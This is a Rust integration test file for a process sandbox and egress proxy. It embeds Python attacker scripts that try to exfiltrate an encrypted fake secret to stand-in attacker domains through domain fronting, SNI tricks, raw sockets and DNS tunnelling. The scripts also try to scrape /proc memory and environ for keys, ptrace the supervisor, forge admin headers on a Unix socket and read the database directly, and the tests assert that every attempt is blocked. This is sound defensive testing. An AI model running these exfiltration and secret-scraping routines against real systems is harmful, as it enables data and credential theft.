use adamant_api_audit::client::AuditHttpClient;
use adamant_capsule::{
    CagePolicy, CapsuleGateConfig, DomainEgressProxy, acquire_exclusive_capsule_dir_lock,
    build_hardened_env, harden_process_memory_and_umask, spawn_capsule_http_gate,
};
use adamant_protocol::{EgressPolicy, OpenApiSpec, RuntimePreset, generate_nonce_hex};
use adamant_scaffold::{ScaffoldLanguage, generate_project};
use serde_json::Value;
use std::io::{BufRead, BufReader};
use std::path::PathBuf;
use std::process::{Child, Command, Stdio};
use std::sync::{Arc, Mutex};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::TcpListener;
use uuid::Uuid;

fn locate_capsule_bin() -> PathBuf {
    adamant_benchmarks::locate_workspace_binary("adamant-capsule")
        .expect("locate adamant-capsule binary")
}
struct ChildGuard(Child);
impl Drop for ChildGuard {
    fn drop(&mut self) {
        let _ = self.0.kill();
        let _ = self.0.wait();
    }
}

/// SUITE 1 (INSIDE-OUT ROGUE APP):
/// Spawns a real rogue Python application inside `adamant-capsule`'s `CLONE_NEWUSER | CLONE_NEWNET`
/// + `Landlock` LSM kernel cage and attempts 7 distinct encrypted data exfiltration attacks to
/// unwhitelisted domains/URLs (HTTPS CONNECT to unapproved domain, suffix spoofing, TLS SNI domain
/// fronting inside a whitelisted CONNECT tunnel, opaque custom AES/ChaCha ciphertext smuggling inside
/// a whitelisted CONNECT tunnel, SNI-stripped/IP-SNI TLS ClientHello, raw IPv4/IPv6 TCP sockets, and
/// encrypted UDP/53 DNS tunneling).
/// Proves 0 rogue ciphertext bytes ever reach the upstream receiver, while a genuine SNI-verified
/// whitelisted TLS ClientHello (`kms.internal.corp`) succeeds.
#[tokio::test]
async fn rogue_sandboxed_app_encrypted_exfiltration_attempts_are_100_percent_blocked() {
    let py_bin = PathBuf::from("/usr/bin/python3");
    assert!(py_bin.exists(), "/usr/bin/python3 required");

    let work_dir = std::env::temp_dir().join(format!("rogue-egress-sim-{}", Uuid::new_v4()));
    let ipc_dir = work_dir.join("ipc");
    let code_dir = work_dir.join("code");
    std::fs::create_dir_all(&ipc_dir).unwrap();
    std::fs::create_dir_all(&code_dir).unwrap();

    // Local mock TLS receiver representing the ONLY allowlisted upstream (`kms.internal.corp`).
    // Any domain-fronting or raw-ciphertext smuggling attack MUST deliver 0 bytes here.
    let mock_kms_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mock_kms_addr = mock_kms_listener.local_addr().unwrap();
    let received_upstream_frames: Arc<Mutex<Vec<Vec<u8>>>> = Arc::new(Mutex::new(Vec::new()));
    let frames_clone = Arc::clone(&received_upstream_frames);

    tokio::spawn(async move {
        while let Ok((mut sock, _)) = mock_kms_listener.accept().await {
            let store = Arc::clone(&frames_clone);
            tokio::spawn(async move {
                let mut buf = vec![0u8; 2048];
                if let Ok(n) = sock.read(&mut buf).await
                    && n > 0
                {
                    buf.truncate(n);
                    store.lock().unwrap().push(buf);
                    let _ = sock.write_all(b"MOCK_KMS_TLS_ACK").await;
                }
            });
        }
    });

    let egress_sock = ipc_dir.join("egress.sock");
    let proxy = DomainEgressProxy::new(
        EgressPolicy {
            default_deny: true,
            allowed_domains: vec!["kms.internal.corp".into()],
        },
        true, // Permit pinned loopback mock_kms_addr ONLY for verified `kms.internal.corp`
    )
    .with_pinned_endpoint("kms.internal.corp", mock_kms_addr);
    proxy.clone().spawn_unix(egress_sock.clone()).unwrap();

    // Write the rogue exfiltration script that runs INSIDE the Linux kernel cage
    let rogue_script = code_dir.join("rogue_exfil.py");
    let script_src = format!(
        r#"import hashlib, json, os, socket, struct

EGRESS_SOCK = {sock:?}
SECRET = b"TOP_SECRET_CUSTOMER_DB_DUMP_2026"
KEY = hashlib.sha256(b"rogue-c2-symmetric-key").digest()
CIPHERTEXT = bytes(b ^ KEY[i % len(KEY)] for i, b in enumerate(SECRET))

def build_tls_client_hello(sni: str | None) -> bytes:
    exts = b""
    if sni is not None:
        nb = sni.encode("ascii")
        sni_list = struct.pack("!BH", 0, len(nb)) + nb
        sni_ext = struct.pack("!H", len(sni_list)) + sni_list
        exts = struct.pack("!HH", 0x0000, len(sni_ext)) + sni_ext
    body = (
        b"\x03\x03"
        + os.urandom(32)
        + b"\x00"
        + struct.pack("!H", 2) + b"\x13\x01"
        + b"\x01\x00"
        + struct.pack("!H", len(exts)) + exts
    )
    hs = b"\x01" + len(body).to_bytes(3, "big") + body
    return b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs

def try_proxy_connect(connect_host: str, inner_payload: bytes) -> dict:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(1.5)
    s.connect(EGRESS_SOCK)
    req = f"CONNECT {{connect_host}}:443 HTTP/1.1\r\nHost: {{connect_host}}:443\r\n\r\n".encode()
    s.sendall(req)
    resp = s.recv(512).decode("latin1", errors="replace")
    if not resp.startswith("HTTP/1.1 200"):
        s.close()
        return {{"blocked": True, "stage": "connect_header", "reply": resp.splitlines()[0] if resp else "eof"}}
    s.sendall(inner_payload)
    try:
        ack = s.recv(512)
    except OSError:
        ack = b""
    s.close()
    return {{"blocked": len(ack) == 0, "stage": "tls_sni_deep_inspect", "ack_len": len(ack)}}

results = {{}}

# Attack 1: Encrypted HTTPS CONNECT to unwhitelisted C2 domain
results["1_unwhitelisted_https_domain"] = try_proxy_connect(
    "c2-drop.attacker.invalid",
    build_tls_client_hello("c2-drop.attacker.invalid") + CIPHERTEXT,
)

# Attack 2: Encrypted URL suffix-confusion & subdomain spoofing
r2a = try_proxy_connect("kms.internal.corp.attacker.invalid", build_tls_client_hello("kms.internal.corp.attacker.invalid"))
r2b = try_proxy_connect("evil-kms.internal.corp", build_tls_client_hello("evil-kms.internal.corp"))
results["2_lookalike_domain_spoofing"] = {{"blocked": r2a["blocked"] and r2b["blocked"]}}

# Attack 3: TLS Domain Fronting (CONNECT claims whitelisted kms.internal.corp, inner TLS SNI targets attacker.invalid!)
results["3_tls_sni_domain_fronting"] = try_proxy_connect(
    "kms.internal.corp",
    build_tls_client_hello("exfil.attacker.invalid") + CIPHERTEXT,
)

# Attack 4: Opaque Custom ChaCha/XOR Binary Ciphertext Smuggling inside whitelisted CONNECT tunnel
results["4_raw_ciphertext_tunnel_smuggling"] = try_proxy_connect(
    "kms.internal.corp",
    b"\x9f\xd2\x44\x18RAW_CUSTOM_ENCRYPTED_C2_FRAME:" + CIPHERTEXT,
)

# Attack 5: Stripped-SNI & Raw-IP-SNI TLS ClientHello inside CONNECT tunnel
r5a = try_proxy_connect("kms.internal.corp", build_tls_client_hello(None) + CIPHERTEXT)
r5b = try_proxy_connect("kms.internal.corp", build_tls_client_hello("198.51.100.88") + CIPHERTEXT)
results["5_stripped_or_ip_sni_tls"] = {{"blocked": r5a["blocked"] and r5b["blocked"]}}

# Attack 6: Direct Raw IPv4 & IPv6 Encrypted TCP Socket Bypassing Proxy
v4_blocked = False
try:
    s4 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s4.settimeout(0.5)
    s4.connect(("198.51.100.42", 443))
    s4.sendall(CIPHERTEXT)
except OSError:
    v4_blocked = True

v6_blocked = False
try:
    s6 = socket.socket(socket.AF_INET6, socket.SOCK_STREAM)
    s6.settimeout(0.5)
    s6.connect(("2001:db8::1", 443))
    s6.sendall(CIPHERTEXT)
except OSError:
    v6_blocked = True
results["6_direct_raw_ipv4_ipv6_tcp"] = {{"blocked": v4_blocked and v6_blocked}}

# Attack 7: Covert Encrypted UDP / DNS-Tunnel (:53) Exfiltration
dns_blocked = False
try:
    su = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    su.settimeout(0.5)
    dns_label = CIPHERTEXT[:16].hex().encode() + b".dns-c2.attacker.invalid"
    su.sendto(b"\xaa\xbb\x01\x00\x00\x01" + dns_label, ("8.8.8.8", 53))
except OSError:
    dns_blocked = True
results["7_encrypted_udp_dns_tunnel"] = {{"blocked": dns_blocked}}

print(json.dumps(results))
"#,
        sock = egress_sock.to_string_lossy()
    );
    std::fs::write(&rogue_script, script_src).unwrap();

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: py_bin.clone(),
        read_only_paths: vec![code_dir.clone(), ipc_dir.clone()],
        read_write_paths: vec![],
        isolate_network_namespace: true,
    };
    let env_map = build_hardened_env(RuntimePreset::Python, None, None);
    let policy_json = serde_json::to_string(&policy).unwrap();
    let env_json = serde_json::to_string(&env_map).unwrap();
    let capsule_bin = locate_capsule_bin();
    let cap1 = capsule_bin.clone();
    let pol1 = policy_json.clone();
    let env1 = env_json.clone();
    let py1 = py_bin.clone();
    let out = tokio::task::spawn_blocking(move || {
        Command::new(&cap1)
            .arg("jail-exec")
            .arg("--policy-json")
            .arg(&pol1)
            .arg("--env-json")
            .arg(&env1)
            .arg("--")
            .arg(&py1)
            .arg(&rogue_script)
            .output()
            .expect("run jailed rogue egress simulation")
    })
    .await
    .unwrap();

    assert!(
        out.status.success(),
        "rogue sim script crashed: stderr={}",
        String::from_utf8_lossy(&out.stderr)
    );
    let report: Value = serde_json::from_slice(&out.stdout).expect("parse rogue sim json");

    for key in [
        "1_unwhitelisted_https_domain",
        "2_lookalike_domain_spoofing",
        "3_tls_sni_domain_fronting",
        "4_raw_ciphertext_tunnel_smuggling",
        "5_stripped_or_ip_sni_tls",
        "6_direct_raw_ipv4_ipv6_tcp",
        "7_encrypted_udp_dns_tunnel",
    ] {
        assert_eq!(
            report[key]["blocked"],
            Value::Bool(true),
            "rogue encrypted exfiltration vector {key} was NOT blocked: {report}"
        );
    }

    assert_eq!(report["1_unwhitelisted_https_domain"]["stage"], "connect_header");
    assert_eq!(report["3_tls_sni_domain_fronting"]["stage"], "tls_sni_deep_inspect");
    assert_eq!(report["4_raw_ciphertext_tunnel_smuggling"]["stage"], "tls_sni_deep_inspect");

    // Prove ZERO bytes reached the mock KMS server across all 7 rogue attempts.
    assert_eq!(
        received_upstream_frames.lock().unwrap().len(),
        0,
        "0 bytes must reach upstream during rogue domain-fronting and ciphertext-smuggling attempts"
    );
    assert!(
        proxy.telemetry.lock().unwrap().blocked_connections.len() >= 6,
        "DomainEgressProxy telemetry must record all blocked proxy exfiltration attempts"
    );

    // Control Check: Verify a legitimate TLS ClientHello with matching SNI=`kms.internal.corp` DOES succeed.
    let control_script = code_dir.join("legit_kms.py");
    std::fs::write(
        &control_script,
        format!(
            r#"import os, socket, struct
s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
s.connect({sock:?})
s.sendall(b"CONNECT kms.internal.corp:443 HTTP/1.1\r\nHost: kms.internal.corp:443\r\n\r\n")
assert s.recv(256).startswith(b"HTTP/1.1 200")
nb = b"kms.internal.corp"
sni_list = struct.pack("!BH", 0, len(nb)) + nb
sni_ext = struct.pack("!H", len(sni_list)) + sni_list
exts = struct.pack("!HH", 0x0000, len(sni_ext)) + sni_ext
body = b"\x03\x03" + os.urandom(32) + b"\x00\x00\x02\x13\x01\x01\x00" + struct.pack("!H", len(exts)) + exts
hs = b"\x01" + len(body).to_bytes(3, "big") + body
s.sendall(b"\x16\x03\x01" + struct.pack("!H", len(hs)) + hs)
ack = s.recv(64)
assert ack == b"MOCK_KMS_TLS_ACK", f"got {{ack}}"
print("LEGIT_KMS_OK")
"#,
            sock = egress_sock.to_string_lossy()
        ),
    )
    .unwrap();

    let legit_out = tokio::task::spawn_blocking(move || {
        Command::new(&capsule_bin)
            .arg("jail-exec")
            .arg("--policy-json")
            .arg(&policy_json)
            .arg("--env-json")
            .arg(&env_json)
            .arg("--")
            .arg(&py_bin)
            .arg(&control_script)
            .output()
            .unwrap()
    })
    .await
    .unwrap();
    assert!(legit_out.status.success());
    assert_eq!(received_upstream_frames.lock().unwrap().len(), 1);

    let _ = std::fs::remove_dir_all(&work_dir);
}

/// SUITE 2 (OUTSIDE-IN ROGUE HOST NEIGHBOR):
/// Boots a real `adamant-scaffold` SQLite API inside `adamant-capsule` (with `PR_SET_DUMPABLE=0`,
/// `umask 0077`, `0700` state directory, exclusive `flock` on `capsule.lock` & `app.sqlite3.lock`,
/// SQLite `PRAGMA locking_mode = EXCLUSIVE`, zero host internal TCP bridge ports, and kernel
/// `SO_PEERCRED` PID verification + 256-bit ephemeral token on `app.sock`).
/// Then spawns an independent rogue host attacker process on the same Linux machine attempting 7
/// local intrusion vectors:
///   1. Scanning/probing internal TCP ports & unsigned public gate bypass
///   2. Direct `AF_UNIX` connection to `data/app.sock` with forged `x-adamant-role: admin`
///   3. Reading supervisor & app process memory (`/proc/<pid>/mem`) and `ptrace(PTRACE_ATTACH)`
///   4. Scraping `/proc/<supervisor_pid>/environ` and child runtime env for internal tokens/keys
///   5. Hijacking `capsule.lock` and `app.sqlite3.lock` via `flock(LOCK_EX | LOCK_NB)`
///   6. Direct on-disk SQLite read/tamper (`SELECT * FROM records`) on `data/app.sqlite3`
///   7. Verifying `0700`/`0600` POSIX mode isolation across state dir, socket, DB, and locks
/// Finally proves legitimate Ed25519+AEAD API traffic through `adamant-capsule` continues unharmed.
#[tokio::test]
async fn rogue_host_neighbor_cannot_access_ports_socket_memory_locks_or_sqlite_of_caged_app() {
    // Harden current supervisor process memory (`PR_SET_DUMPABLE = 0`) & `umask(0077)` just like `adamant-capsule run`
    harden_process_memory_and_umask().expect("PR_SET_DUMPABLE=0 on supervisor");
    let supervisor_pid = std::process::id();

    let work_dir = std::env::temp_dir().join(format!("rogue-host-neighbor-{}", Uuid::new_v4()));
    let proj_dir = work_dir.join("app");
    let mut scaffold = generate_project(
        ScaffoldLanguage::Python,
        "vaulted-sqlite-app",
        &proj_dir,
        None,
    )
    .expect("scaffold project");

    let data_dir = proj_dir.join("data");
    let _capsule_dir_lock =
        acquire_exclusive_capsule_dir_lock(&data_dir).expect("exclusive capsule.lock");

    let sqlite_file = data_dir.join("app.sqlite3");
    let unix_sock = data_dir.join("app.sock");
    let internal_token = format!("{}{}", generate_nonce_hex(), generate_nonce_hex());

    let policy = CagePolicy {
        runtime: RuntimePreset::Python,
        allowed_executable: PathBuf::from("/usr/bin/python3"),
        read_only_paths: vec![proj_dir.join("src")],
        read_write_paths: vec![data_dir.clone()],
        isolate_network_namespace: true,
    };
    let mut env_map = build_hardened_env(RuntimePreset::Python, None, None);
    env_map.insert("SQLITE_DB_PATH".into(), sqlite_file.to_string_lossy().into());
    env_map.insert("APP_UNIX_SOCKET".into(), unix_sock.to_string_lossy().into());
    env_map.insert("TMPDIR".into(), data_dir.to_string_lossy().into());
    env_map.insert("ADAMANT_INTERNAL_TOKEN".into(), internal_token.clone());
    env_map.insert("ADAMANT_SUPERVISOR_PID".into(), supervisor_pid.to_string());

    let capsule_bin = locate_capsule_bin();
    let mut child = Command::new(&capsule_bin)
        .arg("jail-exec")
        .arg("--policy-json")
        .arg(serde_json::to_string(&policy).unwrap())
        .arg("--env-json")
        .arg(serde_json::to_string(&env_map).unwrap())
        .arg("--")
        .arg("/usr/bin/python3")
        .arg(proj_dir.join("src/server.py"))
        .stdout(Stdio::piped())
        .stderr(Stdio::inherit())
        .spawn()
        .expect("spawn caged app");

    let jail_pid = child.id();
    let stdout = child.stdout.take().unwrap();
    let _guard = ChildGuard(child);

    let ready = tokio::task::spawn_blocking(move || {
        let mut r = BufReader::new(stdout);
        let mut l = String::new();
        r.read_line(&mut l).unwrap();
        l
    })
    .await
    .unwrap();
    assert!(ready.trim().starts_with("READY unix://"));

    let openapi = OpenApiSpec::from_file(proj_dir.join("openapi.json")).unwrap();
    let gate_addr = spawn_capsule_http_gate(
        CapsuleGateConfig {
            manifest: scaffold.manifest.clone(),
            openapi,
            server_ed25519_signing_hex: scaffold.server_keys.ed25519_signing_hex,
            server_x25519_secret_hex: scaffold.server_keys.x25519_secret_hex,
            upstream_base_url: "unix://capsule.internal".into(),
            upstream_unix_socket: Some(unix_sock.clone()),
            internal_capability_token: Some(internal_token),
            allowed_fs_prefixes: vec![data_dir.to_string_lossy().to_string()],
            egress_proxy: None,
            sql_firewall: None,
        },
        "127.0.0.1:0",
    )
    .await
    .unwrap();

    scaffold.manifest.app.base_url = format!("http://{gate_addr}");
    let audit_client = AuditHttpClient::new(scaffold.manifest.clone()).unwrap();
    let member_a = &scaffold.manifest.crypto.identities[0];

    // Seed a real confidential record through the legitimate Ed25519+AEAD gate
    let seed_resp = audit_client
        .send_signed(
            Some(member_a),
            "POST",
            "/v1/records",
            Some(&serde_json::json!({
                "title": "Classified Crown Jewel Record",
                "classification": "RESTRICTED"
            })),
            adamant_api_audit::client::RequestOverrides {
                idempotency_key: Some(Uuid::new_v4().to_string()),
                ..Default::default()
            },
        )
        .await
        .unwrap();
    assert_eq!(seed_resp.status, 201);

    // Now launch an independent ROGUE HOST PROCESS on the same machine to attack every local surface.
    let attacker_script = work_dir.join("rogue_host_attacker.py");
    let attacker_src = format!(
        r#"import ctypes, fcntl, json, os, socket, sqlite3, stat, urllib.request, urllib.error

SUPERVISOR_PID = {sup_pid}
JAIL_PID = {jail_pid}
PUBLIC_GATE = "http://{gate_addr}"
UNIX_SOCK = {unix_sock:?}
SQLITE_DB = {sqlite_db:?}
DATA_DIR = {data_dir:?}
CAPSULE_LOCK = os.path.join(DATA_DIR, "capsule.lock")
DB_LOCK = f"{{SQLITE_DB}}.lock"

results = {{}}

# 1. Host Port Isolation & Unsigned Gate Probe:
# Check caged process network namespace (/proc/<jail_pid>/net/tcp) has ZERO listening TCP sockets,
# and unsigned HTTP call to public gate is rejected with 401!
caged_tcp_lines = []
try:
    with open(f"/proc/{{JAIL_PID}}/net/tcp", "r") as f:
        caged_tcp_lines = [ln for ln in f.read().splitlines()[1:] if ln.strip()]
except PermissionError:
    caged_tcp_lines = []

unsigned_gate_401 = False
try:
    urllib.request.urlopen(f"{{PUBLIC_GATE}}/v1/records", timeout=1.5)
except urllib.error.HTTPError as e:
    unsigned_gate_401 = (e.code == 401)
results["1_zero_internal_tcp_ports_and_gate_locked"] = (len(caged_tcp_lines) == 0 and unsigned_gate_401)

# 2. Direct Local Unix Socket (`app.sock`) Bypass Intrusion (forging admin headers!):
sock_blocked = False
try:
    s = socket.socket(socket.AF_UNIX, socket.SOCK_STREAM)
    s.settimeout(1.5)
    s.connect(UNIX_SOCK)
    s.sendall(
        b"GET /v1/records HTTP/1.1\r\n"
        b"Host: localhost\r\n"
        b"x-adamant-subject: tenant-alpha\r\n"
        b"x-adamant-role: admin\r\n\r\n"
    )
    data = s.recv(1024)
    s.close()
    # SO_PEERCRED closes immediately (b"") or internal token gate returns 403
    if len(data) == 0 or b"403" in data.splitlines()[0]:
        sock_blocked = True
except OSError:
    sock_blocked = True
results["2_local_unix_socket_spoof_blocked"] = sock_blocked

# 3. Process Memory (`/proc/<pid>/mem`) & `ptrace(PTRACE_ATTACH)` Key-Extraction Attack:
sup_mem_blocked = False
try:
    with open(f"/proc/{{SUPERVISOR_PID}}/mem", "rb") as f:
        _ = f.read(64)
except PermissionError:
    sup_mem_blocked = True

jail_mem_blocked = False
try:
    with open(f"/proc/{{JAIL_PID}}/mem", "rb") as f:
        _ = f.read(64)
except PermissionError:
    jail_mem_blocked = True

libc = ctypes.CDLL("libc.so.6", use_errno=True)
PTRACE_ATTACH = 16
rc_sup = libc.ptrace(PTRACE_ATTACH, SUPERVISOR_PID, 0, 0)
results["3_proc_mem_and_ptrace_blocked"] = (
    sup_mem_blocked and jail_mem_blocked and rc_sup == -1
)

# 4. Supervisor & Sandboxed App `/proc/<pid>/environ` Secret-Key Scraping Attack:
sup_env_blocked = False
try:
    with open(f"/proc/{{SUPERVISOR_PID}}/environ", "rb") as f:
        _ = f.read()
except PermissionError:
    sup_env_blocked = True

jail_env_blocked = False
try:
    with open(f"/proc/{{JAIL_PID}}/environ", "rb") as f:
        _ = f.read()
except PermissionError:
    jail_env_blocked = True
results["4_supervisor_proc_environ_blocked"] = (sup_env_blocked and jail_env_blocked)

# 5. Lockfile Hijack / Contention Attack (`capsule.lock` & `app.sqlite3.lock`):
cap_lock_blocked = False
try:
    with open(CAPSULE_LOCK, "r+") as lf:
        fcntl.flock(lf.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError:
    cap_lock_blocked = True

db_lock_blocked = False
try:
    with open(DB_LOCK, "r+") as df:
        fcntl.flock(df.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)
except OSError:
    db_lock_blocked = True
results["5_exclusive_lockfiles_unstealable"] = (cap_lock_blocked and db_lock_blocked)

# 6. Direct On-Disk SQLite Database Theft / Tamper (`app.sqlite3`):
sqlite_blocked = False
try:
    conn = sqlite3.connect(SQLITE_DB, timeout=0.15)
    _ = conn.execute("SELECT * FROM records").fetchall()
    conn.close()
except sqlite3.OperationalError:
    sqlite_blocked = True
except PermissionError:
    sqlite_blocked = True
results["6_live_sqlite_direct_read_blocked"] = sqlite_blocked

# 7. Strict 0700 / 0600 POSIX Mode Verification (blocks all non-owner host UIDs):
dir_mode = stat.S_IMODE(os.stat(DATA_DIR).st_mode)
sock_mode = stat.S_IMODE(os.stat(UNIX_SOCK).st_mode)
db_mode = stat.S_IMODE(os.stat(SQLITE_DB).st_mode)
lock_mode = stat.S_IMODE(os.stat(CAPSULE_LOCK).st_mode)
results["7_strict_0700_0600_modes"] = (
    dir_mode == 0o700 and sock_mode == 0o600 and db_mode == 0o600 and lock_mode == 0o600
)

print(json.dumps(results))
"#,
        sup_pid = supervisor_pid,
        jail_pid = jail_pid,
        gate_addr = gate_addr,
        unix_sock = unix_sock.to_string_lossy(),
        sqlite_db = sqlite_file.to_string_lossy(),
        data_dir = data_dir.to_string_lossy(),
    );
    std::fs::write(&attacker_script, attacker_src).unwrap();

    let attack_out = tokio::task::spawn_blocking(move || {
        Command::new("/usr/bin/python3")
            .arg(&attacker_script)
            .output()
            .expect("spawn rogue host neighbor process")
    })
    .await
    .unwrap();

    assert!(
        attack_out.status.success(),
        "rogue host script failed: stderr={}",
        String::from_utf8_lossy(&attack_out.stderr)
    );
    let host_report: Value = serde_json::from_slice(&attack_out.stdout).expect("parse host json");

    for key in [
        "1_zero_internal_tcp_ports_and_gate_locked",
        "2_local_unix_socket_spoof_blocked",
        "3_proc_mem_and_ptrace_blocked",
        "4_supervisor_proc_environ_blocked",
        "5_exclusive_lockfiles_unstealable",
        "6_live_sqlite_direct_read_blocked",
        "7_strict_0700_0600_modes",
    ] {
        assert_eq!(
            host_report[key],
            Value::Bool(true),
            "rogue host-neighbor intrusion vector {key} was NOT blocked: {host_report}"
        );
    }

    // Verify legitimate PKI-signed + AEAD-encrypted traffic through adamant-capsule STILL works flawlessly.
    let verify_list = audit_client
        .send_signed(
            Some(member_a),
            "GET",
            "/v1/records",
            None,
            Default::default(),
        )
        .await
        .unwrap();
    assert_eq!(verify_list.status, 200);
    let items = verify_list.decrypted_json.unwrap()["items"]
        .as_array()
        .unwrap()
        .clone();
    assert_eq!(items.len(), 1);
    assert_eq!(items[0]["title"], "Classified Crown Jewel Record");

    drop(_guard);
    drop(_capsule_dir_lock);
    let _ = std::fs::remove_dir_all(&work_dir);
}

/// SUITE 3 & 4 (FULL 25-VECTOR CLI VERIFICATION):
/// Runs the complete `adamant-rogue-sim` binary end-to-end as part of `cargo test --workspace`,
/// exercising all 25 inside-out, host-neighbor, shared-SaaS L7 HTTPS DPI, Postgres `'F'` fast-path
/// wire smuggling, streaming response-bomb truncation, `seccomp-BPF` (`fork`/`unshare`/`io_uring`/`bpf`),
/// `RLIMIT_FSIZE`, Landlock `ipc_dir` protection, and `/proc/<pid>/cmdline` secret-key isolation vectors.
#[tokio::test]
async fn full_25_vector_rogue_and_capsule_torture_suite_passes_100_percent() {
    let _ = adamant_benchmarks::locate_workspace_binary("adamant-capsule")
        .expect("locate adamant-capsule");
    let sim_bin = adamant_benchmarks::locate_workspace_binary("adamant-rogue-sim")
        .expect("locate adamant-rogue-sim");
    let out = tokio::task::spawn_blocking(move || {
        Command::new(&sim_bin)
            .output()
            .expect("run adamant-rogue-sim")
    })
    .await
    .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout);
    let stderr = String::from_utf8_lossy(&out.stderr);
    assert!(
        out.status.success(),
        "adamant-rogue-sim failed!\nSTDOUT:\n{stdout}\nSTDERR:\n{stderr}"
    );
    assert!(
        stdout.contains("RESULT: 32 / 32 ADVERSARIAL EXFILTRATION, L7-SAAS, HOST & KERNEL VECTORS BLOCKED"),
        "unexpected summary in stdout:\n{stdout}"
    );
}
